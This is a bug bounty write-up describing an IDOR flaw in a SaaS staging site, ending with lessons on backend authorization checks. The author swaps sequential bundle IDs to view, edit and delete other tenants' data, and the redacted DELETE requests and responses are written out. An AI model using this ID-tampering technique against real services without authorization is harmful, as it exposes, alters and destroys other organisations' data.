---
title: 'Horizontal Privilege Escalation via IDOR: Viewing, Editing and Deleting'
tags:
- Cybersecurity
- Security
- Bug Bounty
- IDOR
- Broken Access Control
- Burp Suite
- Pentesting
published: '2025-12-25'
free: true
author: Parth Narula
freedium_url: https://freedium-mirror.cfd/
---

# Horizontal Privilege Escalation via IDOR: Viewing, Editing and Deleting

*Published Dec 25, 2025 · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. UI/Burp screenshots are converted to text below.

A single numeric ID in a URL, changed on a whim, led to being able to view, edit, and ultimately **delete** another company's data — not just read-only exposure, the full read/write/delete chain.

### Finding the Gap

Browsing the services section of a SaaS staging environment in scope. The bundle page looked ordinary — a bundle name, price, number of occasions, a compact edit icon — but the URL ended in a plain numeric ID: `/client/setup/services/bundle/115`.

Page state at ID `115` (converted from screenshot):

```text
Edit punch ticket                                         .../client/setup/services/bundle/115

  [AB]  Amin bundle          About                              [edit]
        Punch ticket           Name: Amin bundle
        Amin Test              Company for payout: Kenthas Klipperia
        6 occasions
        36 months            Settings                             [edit]
        4 000 kr (was 600 kr)   Service: Amin Test
                                Number of occurrences: 6 Occasions
                                Price: 4 000 kr (was 600 kr)
                                Validity period: 36 Months
  [Sälj klippkort]
```

### Step 1 — Bump the ID, See Another Tenant's Data

Changed the ID from `115` to `116`: `/client/setup/services/bundle/116`. The page loaded normally — no error. It was **another company's** bundle entirely: different name, different payout company. One quick change revealed the page simply rendered whatever ID the client supplied, with no check on whether the logged-in user should actually see it.

Page state at ID `116` (converted from screenshot):

```text
Edit punch ticket                                         .../client/setup/services/bundle/116

  [1X]  10 x massage         About                              [edit]
        Punch ticket           Name: 10 x massage
        Massage 6% moms        Company for payout: Adyen company TEST
        10 occasions
        3 months             Settings                             [edit]
        6 600 kr (was 7 300 kr) Service: Massage 6% moms
                                Number of occurrences: 10 Occasions
                                Price: 6 600 kr (was 7 300 kr)
                                Validity period: 3 Months
  [Sälj klippkort]
```

To confirm the pattern held, ID `114` was tried too — same result, another tenant's bundle (`Klippkort kort här`, payout company `Daniel Self Test Onboard AB`):

```text
Edit punch ticket                                         .../client/setup/services/bundle/114

  [KK]  Klippkort kort här   About                                   [edit]
        Punch ticket           Name: Klippkort kort här
        Klippning kort här     Description: För dig med kort här!
        5 occasions             Company for payout: Daniel Self Test Onboard AB
        6 months
        3 000 kr (was 3 250 kr) Settings                             [edit]
                                 Service: Klippning kort här
  [Sälj klippkort]               Number of occurrences: 5 Occasions
                                 Price: 3 000 kr (was 3 250 kr)
                                 Validity period: 6 Months
                                                               [Remove]
```

Confirmed: an IDOR that exposes read access to **any** other company's bundle data — but the read-only question wasn't enough. Could it go further?

### Step 2 — Edit Another Tenant's Data

Clicked the edit button under "About," on the `116` bundle (belonging to the other tenant), changed the price from `6600` to `66000` and the number of occurrences from `10` to `4`, then saved.

Edit dialog, before (converted from screenshot):

```text
Edit Settings
  Service: Massage 6% moms, 20 min · 7 300 kr        [Change]
  Number of occurrences: 10 tillfällen
  Price: 6600 kr        (Ordinary price: 7 300 kr / Punch ticket price: kr6,600)
  Validity period: 3 månader
                                       [Cancel]  [Save changes]
```

Edit dialog, after the values were changed:

```text
Edit Settings
  Service: Massage 6% moms, 20 min · 7 300 kr        [Change]
  Number of occurrences: 4 tillfällen
  Price: 66000 kr       (Ordinary price: 2 920 kr / Punch ticket price: kr66,000)
  Validity period: 3 månader
                                       [Cancel]  [Save changes]
```

Refreshing the victim bundle page at `/client/setup/services/bundle/116` showed the change had actually taken effect there — another company's bundle settings had just been edited by swapping a number in the request:

```text
Edit punch ticket                         .../client/setup/services/bundle/116
                                             [Settings have been saved! ✓]

  [1X]  10 x massage         About
        Punch ticket           Name: 10 x massage
        Massage 6% moms        Company for payout: Adyen company TEST
        4 occasions
        3 months             Settings
        66 000 kr (was 7 300 kr) Service: Massage 6% moms
                                 Number of occurrences: 4 Occasions
                                 Price: 66 000 kr (was 7 300 kr)
                                 Validity period: 3 Months
```

### Step 3 — Delete Another Tenant's Data

Testing deletion next: the "Remove" action triggers a `DELETE` request to an API endpoint shaped like `/extreme/api/booking-bundles/{id}`. Intercepted in Burp:

```http
DELETE /extreme/api/booking-bundles/115 HTTP/1.1
Host: <redacted>
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
X-XSRF-Token: <redacted>
Origin: https://<redacted>
Referer: https://<redacted>/client/setup/services/bundle/118
```

```http
HTTP/1.1 200 OK
Content-Length: 4
Content-Type: application/json; charset=utf-8
Date: Sat, 14 Dec 2024 10:29:16 GMT
Server: Microsoft-IIS/10.0
Access-Control-Allow-Origin: *
Cache-Control: no-cache, no-store, must-revalidate
X-Powered-By: ASP.NET

true
```

The ID in the delete request was then swapped for a victim bundle ID and forwarded:

```http
DELETE /extreme/api/booking-bundles/116 HTTP/1.1
Host: <redacted>
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
X-XSRF-Token: <redacted>
Origin: https://<redacted>
Referer: https://<redacted>/client/setup/services/bundle/118
```

```http
HTTP/1.1 200 OK
Content-Length: 4
Content-Type: application/json; charset=utf-8
Date: Sat, 14 Dec 2024 10:33:25 GMT
Server: Microsoft-IIS/10.0
Access-Control-Allow-Origin: *
Cache-Control: no-cache, no-store, must-revalidate
X-Powered-By: ASP.NET

true
```

Refreshing the UI afterward, the victim bundle was simply gone — the page returned an error state instead:

```text
Edit punch ticket                              .../client/setup/services/bundle/116

  ⓘ The punch tickets are no longer being sold.
  ← Go back                                             [Resume sales] [Remove]

      ✕ Something went wrong
        Reload the page and try again.
        Use the reference 5a69c27b-d8ac-07bd-5a1b-192475c1e384 when contacting
        our support.
                    [Refresh the page - Click here]
```

The pattern repeated across multiple IDs — the API accepted any ID supplied and performed the requested action (view, edit, or delete) without ever confirming the caller was actually authorized to touch that resource.

### Lessons Learned

1. **If you can view it, try to change it.** When an app lets you view another object just by changing an ID, always test edit and delete too — IDOR rarely stops at read access and often extends to full modification or deletion.
2. **UI restrictions mean nothing without backend checks.** Hiding buttons or limiting actions in the interface enforces nothing. Always intercept requests and verify the backend actually checks ownership and permissions.
3. **Simple parameters often lead to serious impact.** Sequential IDs and predictable object references are high-value targets — a single missing authorization check can turn a low-effort test into a multi-tenant data breach or a business-logic compromise.
